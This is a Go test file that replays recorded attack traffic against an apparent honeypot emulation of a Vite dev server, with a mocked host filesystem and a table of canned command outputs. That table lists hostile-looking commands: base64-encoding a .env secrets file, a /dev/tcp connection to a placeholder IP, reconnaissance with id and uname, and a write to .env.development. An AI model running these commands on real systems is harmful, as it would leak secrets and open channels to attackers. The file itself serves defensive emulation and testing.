package vite

import (
	"bufio"
	"bytes"
	"encoding/base64"
	"os"
	"path"
	"path/filepath"
	"regexp"
	"sort"
	"strings"
	"testing"
	"time"
)

// The lab: Vite 7.3.7 on Node 22, `npm run dev -- --host` as uid 1000 in
// /home/azureuser/merchant-dashboard. labHost holds what the recorded server read and ran.

const plugDir = "../../plugins/vite-dev-server"

type labFile struct {
	data     string
	mtime    int64
	readable bool
}

type labHost struct {
	root  string
	files map[string]labFile
	dirs  map[string]bool
	links map[string]string
	cmds  map[string]Exec
	wrote map[string]string
}

func (h *labHost) Root() string             { return h.root }
func (h *labHost) Home() string             { return "/home/azureuser" }
func (h *labHost) User() string             { return "ubuntu" }
func (h *labHost) UID() int                 { return 1000 }
func (h *labHost) Hostname() string         { return "vm" }
func (h *labHost) Kernel() string           { return "6.8.0-1021-azure" }
func (h *labHost) NodeVersion() string      { return "v22.23.5" }
func (h *labHost) PID() int                 { return 4242 }
func (h *labHost) Env() map[string]string   { return map[string]string{"HOME": "/home/azureuser"} }
func (h *labHost) Realpath(p string) string { return h.real(p) }

func (h *labHost) real(p string) string {
	if t, ok := h.links[p]; ok {
		return t
	}
	return p
}

func (h *labHost) Stat(p string) (Info, bool) {
	p = h.real(path.Clean(p))
	if h.dirs[p] {
		return Info{Dir: true, Readable: true}, true
	}
	f, ok := h.files[p]
	if !ok {
		return Info{}, false
	}
	return Info{Size: int64(len(f.data)), Mtime: f.mtime, Readable: f.readable}, true
}

func (h *labHost) Read(p string) (string, error) {
	p = h.real(path.Clean(p))
	if h.dirs[p] {
		return "", ErrIsDir
	}
	f, ok := h.files[p]
	if !ok {
		return "", ErrNoEnt
	}
	if !f.readable {
		return "", ErrAccess
	}
	return f.data, nil
}

func (h *labHost) List(p string) ([]string, error) {
	p = path.Clean(p)
	if !h.dirs[p] {
		return nil, ErrNoEnt
	}
	seen := map[string]bool{}
	for f := range h.files {
		if path.Dir(f) == p {
			seen[path.Base(f)] = true
		}
	}
	for d := range h.dirs {
		if d != "/" && path.Dir(d) == p {
			seen[path.Base(d)] = true
		}
	}
	var out []string
	for n := range seen {
		out = append(out, n)
	}
	sort.Strings(out)
	return out, nil
}

func (h *labHost) Write(p, data string, appendTo bool) error {
	h.wrote[p] = data
	if f, ok := h.files[p]; ok && appendTo {
		data = f.data + data
	}
	h.files[p] = labFile{data, 1797567600000, true}
	return nil
}

func (h *labHost) Exec(line string) Exec {
	if line == "echo VITE_SH=1 >> .env.development; echo ok" { // the one recorded command that writes
		h.Write(h.root+"/.env.development", "VITE_SH=1\n", true)
		return Exec{Stdout: "ok\n"}
	}
	if x, ok := h.cmds[line]; ok {
		return x
	}
	return Exec{Exit: 127}
}

func newLab(t testing.TB) *labHost {
	root := "/home/azureuser/merchant-dashboard"
	h := &labHost{root: root, files: map[string]labFile{}, dirs: map[string]bool{}, links: map[string]string{}, wrote: map[string]string{}}
	mt := map[string]int64{".env": 1797566460314, "vite.config.js": 1797566460304, "eslint.config.js": 1797566394184,
		"README.md": 1797566394184, "index.html": 1797566460312, ".gitignore": 1797566467292, "package-lock.json": 1797566442692,
		"package.json": 1797566433684, "src/index.css": 1797566394185, "src/App.jsx": 1797566460307, "src/App.css": 1797566460308,
		"src/api.js": 1797566460306, "src/main.jsx": 1797566394185, "public/vite.svg": 1797566394185,
		"node_modules/.vite/deps/_metadata.json": 1797567059252, "node_modules/vite/package.json": 1797566442072,
		"node_modules/react/package.json": 1797566441900, ".git/config": 1797566467000}
	read := func(p string) string {
		b, err := os.ReadFile(filepath.Join(plugDir, p))
		if err != nil {
			t.Fatal(err)
		}
		return string(b)
	}
	for rel, m := range mt {
		src := "project/" + rel
		if rel == ".env" {
			src = "recordings/lab/env"
		} else if rel == ".git/config" {
			src = "gitdir/config"
		}
		h.files[root+"/"+rel] = labFile{read(src), m, true}
	}
	h.files["/etc/hostname"] = labFile{read("recordings/lab/etc/hostname"), 1797559656384, true}
	h.files["/etc/passwd"] = labFile{read("recordings/lab/etc/passwd"), 1797565435339, true}
	h.files["/etc/group"] = labFile{"root:x:0:\n", 1797567536070, true}
	h.files["/etc/shadow"] = labFile{"root:*:20000:0:99999:7:::\n", 1797565435339, false}
	h.files["/usr/lib/os-release"] = labFile{read("recordings/lab/usr/lib/os-release"), 1788704983000, true}
	h.links["/etc/os-release"] = "/usr/lib/os-release"
	for f := range h.files {
		for d := path.Dir(f); ; d = path.Dir(d) {
			h.dirs[d] = true
			if d == "/" {
				break
			}
		}
	}
	h.dirs[root+"/node_modules"], h.dirs[root+"/.git"], h.dirs["/tmp"] = true, true, true
	env := read("recordings/lab/env")
	h.cmds = map[string]Exec{
		"echo labrea-rce-7q3":        {Stdout: "labrea-rce-7q3\n"},
		"id":                         {Stdout: "uid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu)\n"},
		"uname -s; echo second-line": {Stdout: "Linux\nsecond-line\n"},
		"echo labrea-nl-7q3":         {Stdout: "labrea-nl-7q3\n"},
		"false":                      {Exit: 1},
		`printf %s a\"b%23c%3Fd&e`:   {Stdout: `a"b%23c%3Fd`, Exit: 127},
		"cat package.json":           {Stdout: h.files[root+"/package.json"].data},
		"timeout 3 bash -c 'echo > /dev/tcp/192.0.2.1/4444'": {Exit: 1},
		"cat .env | base64 -w0":                              {Stdout: base64.StdEncoding.EncodeToString([]byte(env))},
		"id -u":                                              {Stdout: "1000\n"},
		"id -un":                                             {Stdout: "ubuntu\n"},
		"echo one":                                           {Stdout: "one\n"},
		"echo two":                                           {Stdout: "two\n"},
		"uname -a; id":                                       {Stdout: "Linux vm 6.8.0 #1 SMP x86_64 GNU/Linux\nuid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu)\n"},
		"ls":                                                 {Stdout: "README.md\neslint.config.js\nindex.html\nnode_modules\npackage-lock.json\npackage.json\npublic\nsrc\nvite.config.js\n"},
		"echo x7":                                            {Stdout: "x7\n"},
		"echo hi":                                            {Stdout: "hi\n"},
		"echo labrea-worker-7q3 > /tmp/labrea-worker-7q3.txt": {},
	}
	return h
}

// labSite is the recorded answers of one lab run, keyed as the core keys them.
func labSite(t testing.TB, names map[string]string) map[string]*Recorded {
	site := map[string]*Recorded{}
	for key, name := range names {
		b, err := os.ReadFile(filepath.Join(plugDir, "recordings", name+".resp"))
		if err != nil {
			t.Fatal(err)
		}
		r, err := ParseRecorded(b)
		if err != nil {
			t.Fatal(name, err)
		}
		site[key] = r
	}
	return site
}

var run1 = map[string]string{
	"/index.html": "001-index-html", "/@vite/client": "002-vite-client", "/src/main.jsx": "003-src-main-jsx",
	"/src/App.jsx": "004-src-app-jsx", "/src/api.js": "005-src-api-js", "/src/index.css": "006-src-index-css",
	"/src/App.css": "007-src-app-css", "/@react-refresh": "008-react-refresh", "/node_modules/vite/dist/client/env.mjs": "009-vite-env",
	"/node_modules/.vite/deps/react_jsx-dev-runtime.js?v=98095c38": "010-dep-react-jsx-dev-runtime-js",
	"/node_modules/.vite/deps/react.js?v=98095c38":                 "011-dep-react-js",
	"/node_modules/.vite/deps/react-dom_client.js?v=f52f395c":      "012-dep-react-dom-client-js",
	"/src/App.css#direct": "034-src-app-css-text-css", "/src/App.jsx?raw": "035-src-app-raw", "/vite.config.js": "100-vite-config-js",
}

// run3 is the 400s: the replies the plug-in was gated on, from a later lab run (its own deps hash and token).
var run3 = map[string]string{
	"/index.html": "400-index-html", "/@vite/client": "401-vite-client", "/src/main.jsx": "419-main-jsx-curl", "/src/App.jsx": "484-app-jsx",
	"/node_modules/.vite/deps/react.js?v=928b60f1": "494-dep-react", // recorded without ?v: its map names react.js
	"/eslint.config.js":                            "402-eslint-config-js",
}

// run5 is the 600s, a follow-up run: its own deps hash and token, App.jsx recorded after a restart.
var run5 = map[string]string{
	"/index.html": "600-index-html", "/@vite/client": "601-vite-client", "/src/App.jsx": "655-after-restart-app",
	"/node_modules/.vite/deps/react.js?v=6d9e9cad": "621-dep-react-v-t",
	"/src/main.jsx": "630-main-jsx-v", // fetched only with ?v=1: its ids carry the query already
}

var run2 = map[string]string{
	"/index.html": "247-dotdot-be", "/src/api.js?raw": "200-src-api-raw", "/src/main.jsx": "201-src-main-t",
	"/src/App.jsx": "202-src-app-import", "/@id/react": "207-id-react", "/src/api.js": "203-fs-root-api-js",
}

func siteKeys(m map[string]string) []string {
	var out []string
	for k := range m {
		if !strings.Contains(k, "#") {
			out = append(out, k)
		}
	}
	sort.Strings(out)
	return out
}

var dateRE = regexp.MustCompile(`Date: [A-Za-z]{3}, \d\d [A-Za-z]{3} \d{4} \d\d:\d\d:\d\d GMT`)
var indexRE = regexp.MustCompile(`Promise\.all \(index \d\)`)

func normalize(b []byte) string {
	s := dateRE.ReplaceAllString(string(b), "Date: X")
	s = indexRE.ReplaceAllString(s, "Promise.all (index N)")
	return s
}

// known lists recordings the emulation does not reproduce, with the reason.
var known = map[string]string{
	"060-glob-rce-special-chars": "both evaluations fail; Vite reports whichever finished rollup's native parse first (index 1 here), the emulation reports the first",
	"068-glob-obfuscated":        "by policy an obfuscated payload (computed member names, string building) is answered as an options value that threw",
	"436-write-lab4css-css":      "glob race: Vite reported index 1",
	"531-write-config-restore":   "glob race: Vite reported index 1",
	"530-ws-config-restored":     "glob race: the broadcast of 531",
	"500-ws-error-broadcast":     "on connect it gets the error buffered from 449, which the emulation cannot compile; then the glob race",
	"441-get-Lab4-jsx":           "a JSX file the payload wrote: compiling it takes esbuild",
	"442-get-lab4-ts":            "a TS file the payload wrote: compiling it takes esbuild",
	"447-get-lab4-jsx-again":     "a JSX file the payload wrote: compiling it takes esbuild",
	"449-get-lab4-ts-curl":       "a TS file the payload wrote: compiling it takes esbuild",
	"457-be-jsx-markup":          "JSX inside an id ending .jsx: esbuild compiles it to jsxDEV calls",
	"458-be-ts-types":            "TS syntax inside an id ending .ts: esbuild strips it",
	"459-be-tsx-glob":            "esbuild reprints the expressions around a glob in an id ending .tsx",
	"507-ws-new-deps":            "the optimizer found a new dep in that run and reloaded the page; the emulation's deps are fixed",
	"533-touch-src":              "the lab re-optimized deps after a restart: a new browserHash in the imports",
	"634-app-jsx-x-import":       "the site's App.jsx is from after the restart, whose re-optimized deps have a new browserHash",
	"625-dep-metadata":           "the lab's optimizer rewrote _metadata.json during the run (mtime, fileHash)",
	"644-deps-metadata-import":   "the lab's optimizer rewrote _metadata.json during the run (fileHash)",
	"651-allowed":                "the lab's /etc/hostname was written when its namespace started",
}

// batches are the lab runs: from which recording, the site the core answers from recordings, the
// token the server started with and the ones its restarts made, and react's optimized URL.
var batches = []struct {
	from, react string
	site        map[string]string
	tokens      []string
}{
	{"000", "/node_modules/.vite/deps/react.js?v=f32bd9fa", run1, []string{"Z4qttZabxw0G"}},
	{"200", "/node_modules/.vite/deps/react.js?v=f32bd9fa", run2, []string{"Z4qttZabxw0G"}},
	{"400", "/node_modules/.vite/deps/react.js?v=928b60f1", run3, []string{"idyj0tXAXc6-", "BzHqfvWbqwAL"}},
	{"600", "/node_modules/.vite/deps/react.js?v=6d9e9cad", run5, []string{"Mg-XOX76zg-0", "TlBiEwmKcxMw", "wmHI9FR2IO2k", "szP7kxBAD2zw"}},
	{"700", "", map[string]string{}, []string{"x"}},
}

// wsUntil is when the lab's HMR clients hung up: before this recording (default: the next one).
var wsUntil = map[string]string{"500-ws-error-broadcast": "504", "507-ws-new-deps": "510", "510-ws-env-restart": "518",
	"520-ws-config-broken": "525", "530-ws-config-restored": "533", "540-ws-exit": "543", "652-ws-config-valid-restart": "654", "660-ws-kill": "663"}

func TestReplay(t *testing.T) {
	files, _ := filepath.Glob(filepath.Join(plugDir, "recordings", "*.req"))
	sort.Strings(files)
	var h *labHost
	var st State
	var front *Front
	now := time.Date(2026, 12, 18, 4, 11, 7, 0, time.UTC)
	check := func(name string, got []byte) {
		want, _ := os.ReadFile(filepath.Join(plugDir, "recordings", name+".resp"))
		want = regexp.MustCompile(`(?m)\n?\[(no further bytes|\[Errno)[^\n]*\]\n?$`).ReplaceAll(want, nil)
		if normalize(got) == normalize(want) {
			return
		}
		if why, ok := known[name]; ok {
			t.Logf("%s: known difference: %s", name, why)
			return
		}
		g, w := normalize(got), normalize(want)
		i := 0
		for i < len(g) && i < len(w) && g[i] == w[i] {
			i++
		}
		lo := max(0, i-200)
		if d := os.Getenv("VITE_DUMP"); d != "" { // a folder for the whole answers
			os.WriteFile(filepath.Join(d, "got-"+name), []byte(g), 0o644)
			os.WriteFile(filepath.Join(d, "want-"+name), []byte(w), 0o644)
		}
		t.Errorf("%s differs at %d:\n got: %q\nwant: %q", name, i, g[lo:min(len(g), i+300)], w[lo:min(len(w), i+300)])
	}
	type session struct {
		name string
		got  bytes.Buffer
	}
	var open []*session
	hangUp := func(byServer bool, before string) { // the clients whose time is up, or all of them
		var keep []*session
		for _, w := range open {
			if !byServer && before != "" && before < wsUntil[w.name] {
				keep = append(keep, w)
				continue
			}
			if byServer {
				w.got.WriteString("\n[closed by server]\n")
			}
			check(w.name, w.got.Bytes())
		}
		open = keep
	}
	b, down, tokens := -1, false, []string(nil)
	for _, f := range files {
		name := strings.TrimSuffix(filepath.Base(f), ".req")
		hangUp(false, name)
		if b+1 < len(batches) && name >= batches[b+1].from {
			hangUp(false, "")
			b++
			x := batches[b]
			h, st, down, tokens = newLab(t), State{}, false, x.tokens[1:]
			front = &Front{Token: x.tokens[0], Site: labSite(t, x.site),
				Config: Config{Root: h.root, Site: siteKeys(x.site), Deps: map[string]string{"react": x.react}}}
			front.Serve = func(r Request) Response { return Serve(h, r) }
		}
		if name == "300-after-crash" || down { // nothing listens
			check(name, nil)
			continue
		}
		req, _ := os.ReadFile(f)
		var got bytes.Buffer
		hmr := false // the request became an HMR client, checked when it hangs up
		br := bufio.NewReader(bytes.NewReader(req))
		for {
			r, err := ReadRequest(br)
			if err == ErrTooLarge {
				got.WriteString(TooLarge)
				break
			}
			if err == ErrBad {
				got.WriteString(BadRequest)
				break
			}
			if err != nil {
				break
			}
			rep := front.Handle(r, &st, now)
			got.Write(rep.Out)
			// what the core does for the server's HMR clients: an error goes to each, a restart or an exit drops them
			if rep.Res != nil && rep.Res.Error != "" && len(open) > 0 {
				for _, w := range open {
					w.got.Write(Frame(`{"type":"error","err":` + rep.Res.Error + `}`))
				}
				st.Err = ""
			}
			if rep.Restart {
				hangUp(true, "")
				front.Site, front.Token, st = Retoken(front.Site, front.Token, tokens[0], map[string]string{"/@vite/client": "client"}), tokens[0], State{}
				tokens = tokens[1:]
			}
			if rep.Exit {
				hangUp(true, "")
				down = true
			}
			if rep.WS == "hmr" {
				w := &session{name: name}
				w.got.Write(got.Bytes())
				open, hmr = append(open, w), true
				break
			}
			if rep.Close || rep.WS != "" || rep.Crash {
				break
			}
		}
		if !hmr {
			check(name, got.Bytes())
		}
	}
	hangUp(false, "")
}
